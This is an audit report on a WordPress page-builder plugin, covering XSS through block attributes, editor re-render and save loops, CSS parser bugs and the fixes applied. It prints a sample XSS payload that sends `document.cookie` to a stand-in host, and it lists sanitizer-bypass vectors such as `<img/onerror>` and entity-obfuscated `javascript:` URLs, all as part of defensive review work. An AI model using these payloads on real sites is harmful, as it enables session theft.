# Audit: Page Blocks Builder after 0f84022 (Visual mode, hooks, shared classes)

## Status: everything below has been fixed (2026-12-20, not committed)

Every finding in this audit and in the hands-on visual audit of the builder was fixed. Checks after the fixes:

- 299 JS tests pass.
- 39 PHPUnit tests pass, including 6 new tests for the code guard.
- PHPStan reports no errors, and now also checks `includes/class-code-guard.php`.

Verified on Studio (gt-stackless-base, page 65):

- **Block editor:**
  - No idle re-renders.
  - Backspace removes the element, not the block, and undo restores it exactly.
  - Arrow-key selection works.
  - Inline editing refuses scripted links, with a notice.
  - A stale selection is dropped after a code change.
  - Shared classes refuse values WordPress would drop, and show their save status.
- **Frontend builder:**
  - The stale draft warning is gone.
  - Duplicate leaves a single indicator, on the copy.
  - Code edits clear Redo.
  - The theme palette is used in Styles.
  - The old inspector is hidden for code sections.
  - Double-click editing shows a compact toolbar with an "Enter or click away to keep · Esc to cancel" hint.
- **Frontend output:** shared classes print, and alignment skips `<noscript>`.

Where each fix lives:

| Area | Fixes |
| --- | --- |
| Security | `includes/class-code-guard.php`: users without `unfiltered_html` can't add or change Page Block `js`, `css`, `phpExec` or output settings. Their edits keep the stored code. Inline PHP also needs the post author to have `manage_options`. |
| Parser and CSS writer (`source-tree.js`) | Browser-accurate tag scanning; a stronger canvas sanitizer; `:focus-visible` matching; balanced-value checks; cascade-safe rule placement; only emptied rules dropped; nesting support; one-line or multi-line output matching the file; PHP-safe moves; correct implicit closes. |
| Shared classes | No save loop (edit counter), JS validation identical to WordPress, one save in flight per class with retries, per-class conflict recovery, `status()` and `lastError()` with UI, server property order, unknown keys kept, printing in head for linked, region and shortcode sections, readable slugs. |
| PHP render | Alignment targets the right top-level element; section filters apply on every path, so hashes match; Stackless's bundle mode is off in the builder and theme styles are detected robustly; registries memoized; `examples` excluded from the ZIP. |
| Block editor UI | Resize-observer loop; refs for inline edits; IME, plain-text paste and Shift+Enter handling; canvas keyboard (arrows, Alt+arrows, Enter, Escape, Delete); selection fingerprints; CSS mode and field drafts committed to the right element; code panel flush, single focus and pointer-capture resize; Image insert works in the builder; translatable presets; extension controls as components; `pbb.ready()`. |
| Builder | Hook order; one undo step per burst; notices shown; full ancestor-chain check on clicks; one selection indicator; old inspector hidden; theme palette; Add, Grid, AI with no key, draft notice, live patching, scroll kept, renders held while editing, `&nbsp;` normalized, sidebar sizing, unified dialogs, library empty state and fixed height, starter previews in the theme font, performance results line, shortcuts that don't clash and are listed, Preview page shows unsaved changes, accessible names, inspector CSS keeps the file's formatting. |

Known limits that remain:

- Table rows without a written `<tbody>` give source paths that differ from the browser DOM. In the builder such clicks are refused with a notice; the block editor maps by annotated ids, so it's unaffected.
- WordPress refuses `rgb()`, `hsl()` and `url()` in shared classes, so the panel asks for hex, presets or plain values. Section CSS still accepts them.
- Library previews run sandboxed and may not load theme web fonts.
- Not tested: IME composition with a real input method, block themes, and the narrowest builder widths.

---


Read-only audit on 2026-12-20, notes only. Nothing was changed. Scope: commits 5170710 and 0f84022, plus pre-existing code those touch.

**Checks at audit time:**

- `php -l` passes on every changed file.
- PHPStan reports no errors.
- PHPUnit passes: 33 tests.
- The JS suite passes: 269 tests.

Labels:
- **Confirmed** means reproduced with a script, or traced line by line.
- **Suspected** means found by reading the code but not proven.

## Fix before release

| # | Area | Finding | Status |
| --- | --- | --- | --- |
| 1 | Security (existing before 4.4) | **Authors can store XSS through the `js` and `css` attributes.** No save path checks `unfiltered_html`, and block-attribute kses strips tags but not plain JavaScript. A section with `"js":"fetch('//x/?'+document.cookie)"` runs for every visitor and for any admin who previews the page. Covers REST saves, `ajax_builder_apply()` and the block editor. Fix: on save, remove `js`, `css`, `phpExec` and `cssOutput` from Page Blocks when the user lacks `unfiltered_html`, or require that capability of the post author at render. | Confirmed (trace) |
| 2 | Block editor | **The canvas re-renders continuously while an element is selected.** `visual-canvas.js:184` has a ResizeObserver effect with no dependency list. Every render creates a new observer, its first callback calls `setLabelPos()` with a new object, and that causes another render. Every frame re-runs `rulesForElement`, the Styles panel reads, the Layers tree and extension renders. Fix: give it `[]` dependencies, read `placeLabel` from a ref, and skip `setLabelPos` when the position hasn't changed. | Confirmed |
| 3 | Shared classes | **Saving can loop forever.** `save()` (`visual-shared.js:136`) compares `JSON.stringify` of the local rules with the server's, but PHP `clean_rules()` reorders keys (breakpoints, then states, then the `PROPERTIES` order). Setting `padding` and then `display` never matches, so a POST goes out about every 600 ms while the editor is open. Fix: compare a canonical, key-sorted form, or use an edit counter. | Confirmed (7 POSTs in 5 s) |
| 4 | Shared classes | **JS validation is looser than PHP, so some styles show in the editor but never save.** JS skips the 180-character limit, the empty-after-trim check and `safecss_filter_attr()`. Values such as `rgb(0 0 0)`, `rgba()` shadows, `hsl()` and `fit-content()` show live, but the server stores nothing, and with #3 the POSTs never stop. Fix: mirror the server rules in JS, or have the server return the values it dropped. | Confirmed |
| 5 | Frontend builder | **The builder panels can crash.** `builder-visual.js:216` calls `useEffect` after `if ( ! node ) return`. When the selected element disappears (removed, undone, edited in code), React throws a hook-count error and the panel root dies, with no error boundary. The effect also has no dependencies, so `scrollIntoView` runs on every render. Fix: move the effect above the return and give it dependencies. | Confirmed |
| 6 | Frontend builder | **Every keystroke in a Styles field rebuilds everything.** The fields are live, and the builder's `onChange` always checkpoints. Each keystroke takes a full `pushHistory()` snapshot (the builder's own comment at :1584 says not to), a full preview reload with flicker, an index re-render and an autosave. The block editor is fine: Gutenberg merges the steps. Fix: in the builder, commit on blur or debounce, and checkpoint once per burst. | Confirmed |
| 7 | Frontend builder | **The theme-CSS filter misses Stackless's stylesheet bundle.** `stackless_theme_stylesheets_rewrite` runs on `wp_print_styles` at `PHP_INT_MAX` and points the `src` at `uploads/stackless/css/…` before `print_styles_array`, so the themes-directory check fails. GT has bundle mode on, so the "red swatches and big fonts" fix likely fails on the live site even though it works on Studio. Also missed: relative or protocol-relative `src`, extra theme roots, and inline-only theme handles. Fix: on builder requests, force Stackless's stylesheet mode to `default` (filter `stackless_theme_stylesheets_mode`), or record theme handles at `wp_enqueue_scripts` before any rewrite. Compare paths with `wp_make_link_relative()`. | Confirmed (by reading Stackless) |
| 8 | Block editor | **An inline text edit removes event handlers from the source.** On the canvas, `annotate()` swaps `on*` attributes and `javascript:` URLs for `data-pbv-blocked-N`, and `cleanInnerHtml` strips every `data-pbv*`. Editing the text of `<p>Read <a onclick="track()" href="javascript:…">more</a></p>` saves the link without its `onclick` and `href`. Fix: refuse inline editing when a descendant has blocked attributes, or restore them from the source before committing. | Confirmed |

## Should fix

**Shared classes**

- **An edit made during a failed save is never retried.** While a save is in flight, the debounce skips, and only the success path re-saves. Fix: re-arm on error. (`visual-shared.js:144-191`, confirmed)
- **The editor can cause a 409 conflict against itself.** A re-save scheduled from `save().then()` doesn't set `queued`, so with latency over 600 ms a second POST goes out with a stale hash. `load(true)` then replaces every record, which can drop other classes' unsaved edits. Fix: one serial save queue per class. (Confirmed at 1500 ms latency)
- **Save failures are silent.** Nothing listens to `pbb.sharedClass.error`. The editor keeps showing values that never saved. Fix: show a notice and keep the dirty state. (Confirmed)
- **`createShared()` uses a stale closure.** After the async create, `ctx.setAttribute` patches the HTML captured at click time and reselects the old element. (`visual-panels.js:836`, confirmed)
- **Shared classes are missing or late outside post content.** Theme-builder regions and the `[page_block]` shortcode call `render_library_block()` without the `render_block` filter, so their `pbb-class-*` CSS never prints. Linked library sections in post content print theirs in the footer, which causes a flash of unstyled content. Fix: scan library rows in `output_head()`, and collect inside `render_library_block()`. (Confirmed)
- **Filtered breakpoints, states or properties lose stored rules.** If an extension that added one is deactivated, the next save drops those rules for good, because `clean_rules()` runs on save. Fix: keep unknown keys in storage and filter only when compiling.

**Editing correctness**

- **CSS mode can write one element's rules onto another.** CssEditor isn't keyed by element, and clicking a new element on the canvas can re-render before the textarea blurs. The draft then commits with `exact` to the new selector, replacing its declarations. Fix: key it by element, selector and context, and flush before the selection changes. (Suspected, timing)
- **Typed ID, alt or attribute values are lost on reselect.** `CommitField` commits on blur, but the panel remounts first. Fix: commit on unmount. (Suspected)
- **The code panel's debounce can overwrite newer edits.** During its 300 ms window, outside changes are ignored, then the CodeMirror text is written over them. Fix: flush on blur and before any visual commit. (`visual-dock.js:97-157`, confirmed path)
- **An inline text commit uses stale HTML.** The listeners capture `html` at `startEdit`, so content that changes during editing is overwritten. Fix: read the current attributes from a ref at commit time. (Suspected)
- **Selections go stale after undo or code edits.** In the block editor, a path that still resolves now points at a different element. In the builder, `restoreSnapshot()` never clears the selection. Fix: store the tag plus a fingerprint with the path, and call `builderVisual.clear()` on undo and redo. (Confirmed)
- **Builder clicks can map to the wrong element.** Paths are DOM child indexes in the rendered preview, so section JS, expanded shortcodes or parser fixups shift them, and only the clicked tag is checked. Fix: emit `data-pbv` ids in builder preview markup, or verify the whole ancestor chain. (Suspected)
- **Inline editing edge cases:** Enter during IME composition commits half a word. Pasting rich HTML saves it raw (Google Docs spans, `style=`). Shift+Enter is dropped on text-only elements. Fix: check `isComposing`, paste as plain text, and handle `<br>`. (Confirmed)
- **Keyboard leaks to Gutenberg.** With an element selected (not text editing), Backspace or Delete can delete the whole Page Block, and Enter adds a paragraph. Fix: a canvas `onKeyDown` for Delete, Escape and arrows that stops propagation. (Suspected)

**Builder and UI**

- **The inserter's Image does nothing in the builder.** It calls `window.gtPbVisual.pickImage`, which the builder doesn't load. Fix: use `gtPbVisualContext.pickImage`. (`visual-insert.js:97`, confirmed)
- **Builder notices never show.** The `notice` callback doesn't re-render. (`builder-visual.js:188`, confirmed)
- **The code panel steals focus.** `dock.focus` stays in the store, so reselecting a block focuses CodeMirror at the old offset. Fix: clear it once used. (Confirmed)

**Hooks**

- **`gt_pb_section_css` can print CSS twice.** `collect_css_for_head()` moves the unfiltered CSS into `<head>`, while `render_section()` dedupes on the filtered hash, so a filter that changes the CSS prints both copies. File mode then misses its sha256 lookup and inlines on every render.
- **Some render paths skip the filters.** `gt_pb_section_js` is skipped for `output=file`. The CSS, JS and HTML filters don't run for linked library sections, and the HTML filter doesn't run for native content. Fix: apply the filters in the collectors, or document which paths each filter covers.

**Parser and CSS writer**

- **Canvas sanitizer gaps (defense in depth).** These pass through and run in the editor document:
  - `<img/onerror=…>`, because the tag regex needs whitespace after the name.
  - `javascript:` hidden with entities or tabs (`&colon;`, `&#x09;`, `&#106` with no semicolon).
  - `srcdoc`, `<object data>`, `<embed src>`, `<base href>`, and SVG `animate` or `set` with `to="javascript:"`.

  Content is kses-filtered for users without `unfiltered_html`, so the risk is mostly self-XSS or admin-to-admin. Fix: neutralise on the parsed DOM using the browser's normalised URLs. (`source-tree.js:301`, confirmed)
- **`:focus-visible` and `:focus-within` rules don't match.** `matchableSelector` turns `.btn:focus-visible` into `.btn-visible`. Fix: try the longer names first, or use `(?![\w-])`. (`source-tree.js:684`, confirmed)
- **The CSS writer accepts unbalanced values.** `calc(1px`, a trailing `\` or an open quote corrupts the rest of the rule on the next parse. Fix: reject them. (Confirmed)
- **New rules can be placed where they lose the cascade.** A new mobile rule goes into the last existing `@media` block even when a base rule for that selector comes later. A two-level context (`@supports` with `@media`) loses `@supports` and duplicates on every edit; that is reachable only through the API. Fix: place after the last matching base rule, and refuse nested contexts. (Confirmed)

## Low priority

**Parser and CSS writer**

- `dropEmptyRules` removes unrelated empty rules (an authored `.keep-me {}`). Fix: drop only what this edit emptied.
- Appending after a trailing comment with no `;` merges declarations (`color: red /* x */ margin: 0;`).
- `renameTag` on an element with no closing tag (`<li>a<li>b`) produces a div that swallows its siblings. Renaming to `plaintext`, `xmp`, `iframe`, `noscript` or `template` is allowed.
- `append` into an unclosed wrapper returns a path that doesn't resolve. After an unterminated `<!--`, the insert lands inside the comment.
- The parser differs from the browser for a stray quote in an unquoted attribute, and for `<p><span>a<div>` (it doesn't close `p` by scope).
- `move` and `relocate` ignore PHP control flow, so swapping across `<?php if ?>` changes what's gated. Not reachable from the UI, because Visual mode refuses sections with `<?`. API only.
- `classesIn()` and `shared_classes_in()` also match `data-class="pbb-class-…"`, so extra CSS is printed. Same on both sides.
- `RAW` misses `noscript`, `iframe`, `xmp` and `noembed`, so `data-pbv` lands in raw text. Mostly harmless.
- Native CSS nesting isn't understood: nested rules parse as declarations.

**Shared classes**

- `compile()` declaration order differs between JS (insertion order) and PHP (`PROPERTIES` order). That only matters if a filter adds longhands next to shorthands.
- `readDeclarations` lets a later plain declaration beat an earlier `!important`, so the panel can show a value the browser doesn't use.
- PHP `compile()` re-runs `clean_rules()`, `states()` and `breakpoints()` (each an `apply_filters`) inside loops, plus one `get_page_by_path` per class. Fix: memoize per request.
- `save_class` slugs for non-Latin titles become percent-encoded hex.

**PHP**

- `apply_alignment()` can put the class on the wrong element. The tag processor doesn't skip `noscript` or `template` contents, so `<noscript><img></noscript><section>` aligns the `img`. A leading SVG sprite, skip link or hidden input also gets it, and only the first of several top-level siblings is aligned. Below WP 6.2 nothing happens, though the Align control still shows.
- Inline PHP runs for anyone with `unfiltered_html` when both PHP constants are set; on a single site Editors have that. Existing before 4.4 and by design, but worth requiring the post author to have `manage_options`.
- `gt_pb_before_render_section` and `gt_pb_after_render_section` fire twice when SEO plugins run `the_content` in `<head>`. Document it.

**Editor UI**

- The code panel's resize drag uses the admin document, so dragging over the editor iframe loses `mousemove` and `mouseup`. Fix: pointer capture.
- Every caret move in the code panel re-parses the HTML and dispatches a selection, even for the same element. The `fromCursor` flag can stay set and skip the next scroll.
- `pbb.api.ready` fires before dependents can listen. The builder's `pbb.element.selected` payload isn't the full ctx the docs promise. A canvas double-click fires `pbb.element.selected` three times. After every edit, the store's `tag` is null.
- Extension `render( ctx )` is called inline, so a control that uses hooks breaks when `isVisible` changes which controls show. Fix: wrap each control in its own component.
- Clearing a live style field drops the rule, and retyping recreates it before the first `@media`, which can change the rule order.
- The builder capture click never calls `preventDefault`. `isEnabled` is never passed to `mount`.

**i18n, accessibility and packaging**

- `__( 'Visual edit' )` in `block-editor.js` has no text domain, matching that file's existing style. Inserter preset content isn't translatable.
- Selecting on the canvas is mouse-only; the Layers tree is the keyboard path. Moving in the tree has no keyboard equivalent beyond sibling up and down.
- `examples/` ships in the ZIP. It's inert, but add it to `.distignore` if unwanted.

## Checked and fine

- Shared-class CSS is printed unescaped but is safe:
  - names are limited to `[a-z0-9-]` and widths are cast to int;
  - state suffixes can't contain braces;
  - property names are checked by regex;
  - values reject `;{}<>@\`, comments, `url(` and `!important`, then pass `safecss_filter_attr`.
- `/pbb/v1/design-classes` requires `edit_posts` to read and `manage_options` to write.
- `gt_pb_main_attributes` allows only `class`, `tabindex`, `data-*` and `aria-*`, with escaping. `id` and `role` can't be overridden, and the meta is protected.
- The builder keeps `wp-components`, `dashicons`, media views and the `gt-pb-*` styles. Removing theme CSS doesn't remove anything it needs.
- WP 6.0 and PHP 8.1 compatibility: the tag processor is guarded, and `createRoot` and `setDeviceType` have fallbacks.
- The store clear across several Page Blocks is guarded by `clientId`. Gutenberg merges same-attribute updates into one undo step.
- `gt_pb_loaded` fires correctly, and each script handle has translations set with the `page-blocks-builder` domain.
